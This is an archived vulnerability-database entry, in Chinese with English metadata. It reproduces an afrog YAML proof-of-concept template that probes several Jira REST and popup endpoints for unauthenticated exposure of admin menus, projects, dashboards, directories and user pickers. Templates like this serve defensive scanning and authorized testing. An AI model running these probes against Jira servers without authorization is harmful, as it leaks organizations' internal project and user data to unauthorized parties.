---
title: 'jira-unauthenticated: Jira Unauthenticated Admin Projects'
cve: ''
severity: 低危
type: ''
vendor: atlassian
product: jira
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/jira-unauthenticated.yaml
biupoc_url: https://poc.biu.life/ti/pIGU5yD5w_q7uOmL21IGA0a0OZu77qPgJydJoOTRmyIxyAWeaVwFoZdrNneR3A_s3TJosfYayrAzWtNtiFnORWB6iMU
references:
- https://www.scribd.com/document/750003702/nykaa
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/Faizee-Asad/JIRA-Vulnerabilities
- https://github.com/0x48piraj/jiraffe
- https://github.com/anmolksachan/JIRAya
- https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/jira.md
- https://support.atlassian.com/jira/kb/restrict-unauthenticated-access-for-some-jira-endpoints/
- https://jira.atlassian.com/browse/JRASERVER-73926
- https://www.invicti.com/web-application-vulnerabilities/jira-projects-accessible-anonymously
---

# jira-unauthenticated: Jira Unauthenticated Admin Projects

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pIGU5yD5w_q7uOmL21IGA0a0OZu77qPgJydJoOTRmyIxyAWeaVwFoZdrNneR3A_s3TJosfYayrAzWtNtiFnORWB6iMU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：jira
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jira Unauthenticated Admin Projects

## PoC

```yaml
id: jira-unauthenticated

info:
  name: Jira Unauthenticated Admin Projects
  author: TESS
  severity: info
  verfied: true
  description: |-
    Jira Unauthenticated Admin Projects
  tags: jira,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /rest/menu/latest/admin
    expression: response.status == 200 && response.body.bcontains(b'key') && response.body.bcontains(b'link') && response.body.bcontains(b'label') && response.body.bcontains(b'self') && response.headers["set-cookie"].icontains("atlassian.xsrf.token")
  r1:
    request:
      method: GET
      path: /rest/api/2/dashboard?maxResults=100
    expression: response.status == 200 && response.body.bcontains(b'dashboards') && response.body.bcontains(b'startAt') && response.body.bcontains(b'maxResults')
  r2:
    request:
      method: GET
      path: /rest/config/1.0/directory
      follow_redirects: true
    expression: response.status == 200 && response.body.bcontains(b'jaxbDirectoryContents')
  r3:
    request:
      method: GET
      path: /rest/api/2/projectCategory?maxResults=1000
    expression: response.status == 200 && response.body.bcontains(b'self') && response.body.bcontains(b'description') && response.body.bcontains(b'name')  && response.headers["set-cookie"].icontains("atlassian.xsrf.token")
  r4:
    request:
      method: GET
      path: /rest/api/2/project?maxResults=100
    expression: response.status == 200 && response.body.bcontains(b'projects') && response.body.bcontains(b'startAt') && response.body.bcontains(b'maxResults')
  r5:
    request:
      method: GET
      path: /rest/api/2/resolution
    expression: response.status == 200 && response.body.bcontains(b'self') && response.body.bcontains(b'description') && response.body.bcontains(b'name') && response.headers["set-cookie"].icontains("atlassian.xsrf.token")
  r6:
    request:
      method: GET
      path: /rest/api/2/screens
    expression: response.status == 200 && response.body.bcontains(b'"id":') && response.body.bcontains(b'"name":') && response.body.bcontains(b'"description":')
  r7:
    request:
      method: GET
      path: /secure/popups/UserPickerBrowser.jspa
    expression: response.body.bcontains(b'user-picker')
expression: r0() || r1() || r2() || r3() || r4() || r5() || r6() || r7()
```

独立文件：[`pocs/2025/2025_jira-unauthenticated-jira-unauthenticated-admin-projects.yaml`](../../pocs/2025/2025_jira-unauthenticated-jira-unauthenticated-admin-projects.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/jira-unauthenticated.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/Faizee-Asad/JIRA-Vulnerabilities
- https://github.com/0x48piraj/jiraffe
- https://github.com/anmolksachan/JIRAya
- https://github.com/six2dez/pentest-book/blob/master/enumeration/webservices/jira.md
- https://support.atlassian.com/jira/kb/restrict-unauthenticated-access-for-some-jira-endpoints/
- https://jira.atlassian.com/browse/JRASERVER-73926
- https://www.invicti.com/web-application-vulnerabilities/jira-projects-accessible-anonymously
